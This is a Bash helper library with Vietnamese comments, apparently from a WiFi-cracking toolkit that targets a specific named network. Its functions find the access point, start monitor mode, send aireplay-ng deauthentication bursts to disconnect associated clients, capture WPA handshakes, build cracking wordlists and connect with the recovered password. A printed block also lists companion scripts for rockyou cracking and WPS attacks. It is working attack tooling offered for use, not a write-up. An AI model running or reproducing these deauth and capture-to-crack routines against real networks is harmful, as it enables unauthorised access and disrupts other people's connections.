#!/usr/bin/env bash
# Shared: resolve SSID → BSSID, channel, paths.
# shellcheck disable=SC2034

target_init() {
  local default_ssid="${1:-KB-NOIBO}"
  SSID="${TARGET_SSID:-$default_ssid}"
  IFACE="${TARGET_IFACE:-wlan0}"
  MON="${IFACE}mon"
}

# slug "KB-NOIBO" → "kb-noibo", "TaiChau" → "taichau"
target_slug() {
  echo "$1" | tr '[:upper:]' '[:lower:]' | tr -cs 'a-z0-9' '-' | sed 's/^-//;s/-$//'
}

# Kênh nmcli → hcxdumptool 7.x (vd. 11 → 11a, 36 → 36b)
target_hcx_channel() {
  local chan="$1"
  if (( chan >= 1 && chan <= 14 )); then
    echo "${chan}a"
  elif (( chan >= 36 && chan <= 177 )); then
    echo "${chan}b"
  else
    echo "${chan}c"
  fi
}

# Quét nmcli, chọn AP cùng SSID có signal mạnh nhất (hỗ trợ SSID có dấu cách).
target_resolve() {
  local ssid="$1"
  local iface="${2:-wlan0}"
  local best_signal=0 best_bssid="" best_chan=0

  nmcli radio wifi on 2>/dev/null || true
  nmcli dev wifi rescan ifname "$iface" 2>/dev/null || nmcli dev wifi rescan 2>/dev/null || true
  sleep 3

  while IFS= read -r line; do
    [[ -z "$line" ]] && continue
    # nmcli -t: "C6-814 5G:98\:00\:6A\:38\:94\:92:36:70"
    [[ "$line" =~ ^(.+):([0-9]+):([0-9]+)$ ]] || continue
    local rest="${BASH_REMATCH[1]}"
    local chan="${BASH_REMATCH[2]}"
    local signal="${BASH_REMATCH[3]}"
    [[ "$rest" =~ ^(.+):((([0-9A-Fa-f]{2}\\:){5}[0-9A-Fa-f]{2}))$ ]] || continue
    local name="${BASH_REMATCH[1]}"
    local bssid="${BASH_REMATCH[2]//\\:/:}"

    [[ "$name" == "$ssid" ]] || continue
    (( signal >= best_signal )) || continue
    best_signal=$signal
    best_bssid=$bssid
    best_chan=$chan
  done < <(nmcli -t -f SSID,BSSID,CHAN,SIGNAL dev wifi list ifname "$iface" 2>/dev/null)

  if [[ -z "$best_bssid" ]]; then
    echo "[-] Không thấy SSID '$ssid' — bật WiFi và thử lại." >&2
    nmcli -f SSID,BSSID,CHAN,SIGNAL dev wifi list 2>/dev/null | head -15 >&2 || true
    return 1
  fi

  BSSID=$best_bssid
  CHANNEL=$best_chan
  SIGNAL=$best_signal
  echo "[*] $ssid → BSSID $BSSID · kênh $CHANNEL · signal ${SIGNAL}%"
}

# Gợi ý bước tiếp khi PMKID không ra hash
target_pmkid_fail_next_steps() {
  local ssid="$1"
  echo ""
  echo "=== Bước tiếp (PMKID không dùng được) ==="
  echo ""
  echo "1. Handshake + deauth (cách chính — cần client online):"
  echo "   sudo ./capture-auto.sh '$ssid' 45"
  echo "   ./crack-rockyou.sh '$ssid'"
  echo ""
  echo "2. Full một lệnh (capture → crack rockyou → connect):"
  echo "   sudo ./e2e-aircrack.sh '$ssid'"
  echo ""
  echo "3. Thử WPS (nếu router bật — hay tắt trên TP-Link mới):"
  echo "   sudo ./wps-scan.sh '$ssid'"
  echo ""
  echo "4. Card Intel hay fail inject → USB WiFi ngoài (Alfa AWUS036ACH)"
}

target_set_paths() {
  local ssid="$1"
  local slug
  slug=$(target_slug "$ssid")
  CAP_SLUG="$slug"
  CAP="$ROOT/captures/$slug"
  CAP_FILE="$ROOT/captures/${slug}-01.cap"
  WL_TARGET="$ROOT/wordlists/${slug}-target.txt"
  WL10K="$ROOT/wordlists/10k-most-common.txt"
  COMBINED="$ROOT/wordlists/.combined-${slug}.txt"
}

target_build_wordlist() {
  COMBINED="/tmp/wifi-combined-${CAP_SLUG:-unknown}.txt"
  : > "$COMBINED"
  [[ -f "$WL_TARGET" ]] && cat "$WL_TARGET" >> "$COMBINED"
  [[ -f "$WL10K" ]] && cat "$WL10K" >> "$COMBINED"
  if [[ ! -s "$COMBINED" ]]; then
    echo "[-] Không có wordlist — thêm $WL_TARGET hoặc $WL10K" >&2
    return 1
  fi
  echo "[*] Wordlist: $COMBINED ($(wc -l < "$COMBINED") dòng)"
}

target_has_handshake() {
  local cap="${1:-$(target_latest_cap)}"
  [[ -f "$cap" ]] || return 1
  local out
  out=$(aircrack-ng "$cap" 2>&1)
  echo "$out" | grep -qi 'no EAPOL' && return 1
  echo "$out" | grep -qE '\([1-9][0-9]* handshake\)' && return 0
  return 1
}

# File .cap mới nhất cho slug hiện tại (airodump tạo -01, -02, ...)
target_latest_cap() {
  local cap="${CAP_FILE:-}"
  if [[ -n "$cap" ]]; then
    local base dir prefix
    dir=$(dirname "$cap")
    prefix=$(basename "$cap" | sed 's/-[0-9][0-9]\.cap$//')
    local latest
    latest=$(ls -1 "$dir/${prefix}"-*.cap 2>/dev/null | sort -V | tail -1)
    [[ -n "$latest" ]] && { echo "$latest"; return; }
  fi
  echo "${CAP_FILE:-}"
}

# Số AP cùng SSID trong scan nmcli
target_ap_count() {
  local ssid="$1" iface="${2:-wlan0}"
  local n=0
  while IFS= read -r line; do
    [[ "$line" =~ ^(.+):((([0-9A-Fa-f]{2}\\:){5}[0-9A-Fa-f]{2})):[0-9]+:[0-9]+$ ]] || continue
    [[ "${BASH_REMATCH[1]}" == "$ssid" ]] && n=$((n + 1))
  done < <(nmcli -t -f SSID,BSSID,CHAN,SIGNAL dev wifi list ifname "$iface" 2>/dev/null)
  echo "$n"
}

# BSSID có handshake trong file .cap
target_handshake_bssid() {
  local cap="${1:-$(target_latest_cap)}"
  aircrack-ng "$cap" 2>&1 | awk '/\([1-9][0-9]* handshake\)/ {print $2; exit}'
}

# Client đang **associated** với AP (không tính probe "(not associated)")
target_has_station() {
  local csv
  csv=$(ls -1 "${CAP}"-*.csv 2>/dev/null | sort -V | tail -1)
  [[ -f "$csv" ]] || return 1
  local n
  n=$(awk -F',' -v b="$BSSID" 'NR > 1 {
    gsub(/^ +| +$/, "", $1); gsub(/^ +| +$/, "", $6)
    if (toupper($6) == toupper(b) && $1 !~ /not associated/ && $1 ~ /^([0-9A-Fa-f]{2}:){5}/) c++
  } END { print c + 0 }' "$csv")
  [[ "$n" -gt 0 ]]
}

# In thống kê nhanh từ CSV airodump (debug vì sao chưa handshake)
target_capture_stats() {
  local csv ap_data n
  csv=$(ls -1 "${CAP}"-*.csv 2>/dev/null | sort -V | tail -1)
  if [[ ! -f "$csv" ]]; then
    echo "[.] Chưa có file CSV — airodump mới khởi động?"
    return
  fi
  ap_data=$(awk -F',' -v b="$BSSID" '
    $1 ~ /^BSSID/ { ap=1; next }
    $1 ~ /^Station MAC/ { ap=0; next }
    ap {
      gsub(/^ +| +$/, "", $1); gsub(/^ +| +$/, "", $11)
      if (toupper($1) == toupper(b)) { print $11; exit }
    }' "$csv")
  n=$(awk -F',' -v b="$BSSID" 'NR > 1 {
    gsub(/^ +| +$/, "", $1); gsub(/^ +| +$/, "", $6)
    if (toupper($6) == toupper(b) && $1 !~ /not associated/ && $1 ~ /^([0-9A-Fa-f]{2}:){5}/) c++
  } END { print c + 0 }' "$csv")
  echo "[.] AP #Data=${ap_data:-0} · client associated=${n:-0} · BSSID $BSSID ch${CHANNEL}"
}

target_bssids_with_clients() {
  local csv
  csv=$(ls -1 "${CAP}"-*.csv 2>/dev/null | sort -V | tail -1)
  [[ -f "$csv" ]] || return 0
  awk -F',' -v b="$BSSID" 'NR > 1 {
    gsub(/^ +| +$/, "", $1); gsub(/^ +| +$/, "", $6)
    if (toupper($6) == toupper(b) && $1 !~ /not associated/ && $1 ~ /^([0-9A-Fa-f]{2}:){5}/) print $6
  }' "$csv" | sort -u
}

target_deauth_active_aps() {
  local mon="$1"
  local n=0
  while IFS= read -r ap; do
    [[ -z "$ap" ]] && continue
    echo "[*] Deauth → $ap"
    aireplay-ng --ignore-negative-one -0 8 -a "$ap" "$mon" 2>/dev/null || true
    n=$((n + 1))
  done < <(target_bssids_with_clients)
  [[ "$n" -gt 0 ]]
}

# MAC client đang associated với BSSID mục tiêu
target_associated_clients() {
  local csv
  csv=$(ls -1 "${CAP}"-*.csv 2>/dev/null | sort -V | tail -1)
  [[ -f "$csv" ]] || return 0
  awk -F',' -v b="$BSSID" 'NR > 1 {
    gsub(/^ +| +$/, "", $1); gsub(/^ +| +$/, "", $6)
    if (toupper($6) == toupper(b) && $1 !~ /not associated/ && $1 ~ /^([0-9A-Fa-f]{2}:){5}/) print $1
  }' "$csv" | sort -u
}

# Deauth từng client rồi chờ reconnect (nhịp — không spam liên tục)
target_deauth_burst() {
  local mon="$1" ap="$2" wait="${3:-18}"
  local n=0 cli
  while IFS= read -r cli; do
    [[ -z "$cli" ]] && continue
    echo "[*] Deauth burst → $cli @ $ap"
    aireplay-ng --ignore-negative-one -0 8 -a "$ap" -c "$cli" "$mon" 2>/dev/null || true
    n=$((n + 1))
  done < <(target_associated_clients)
  if [[ "$n" -eq 0 ]]; then
    echo "[*] Deauth broadcast @ $ap"
    aireplay-ng --ignore-negative-one -0 8 -a "$ap" "$mon" 2>/dev/null || true
  fi
  echo "[*] Chờ reconnect ${wait}s..."
  local t=0 step=5
  while (( t < wait )); do
    sleep "$step"
    t=$((t + step))
    if target_has_handshake "$(target_latest_cap)"; then
      return 0
    fi
  done
  return 1
}

target_cleanup_monitor() {
  airmon-ng stop "$MON" 2>/dev/null || true
  systemctl start NetworkManager 2>/dev/null || true
}

# Khởi động lại monitor khi airodump crash (Intel iwlwifi hay gặp)
target_restart_monitor() {
  echo "[*] Khởi động lại $MON ..."
  airmon-ng stop "$MON" 2>/dev/null || true
  sleep 2
  if ! airmon-ng start "$IFACE" 2>/dev/null; then
    airmon-ng check kill 2>/dev/null || true
    sleep 1
    airmon-ng start "$IFACE"
  fi
  sleep 1
  ip link show "$MON" &>/dev/null || { echo "[-] Không tạo được $MON"; return 1; }
}

target_start_airodump() {
  local extra=("$@")
  airodump-ng "$MON" --ignore-negative-one "${extra[@]}" -w "$CAP"
}

target_connect() {
  local ssid="$1" pass="$2" bssid="$3" iface="${4:-wlan0}"
  nmcli radio wifi on 2>/dev/null || true
  sleep 2
  nmcli dev wifi connect "$ssid" password "$pass" bssid "$bssid"
  nmcli -g GENERAL.STATE,IP4.ADDRESS dev show "$iface"
}
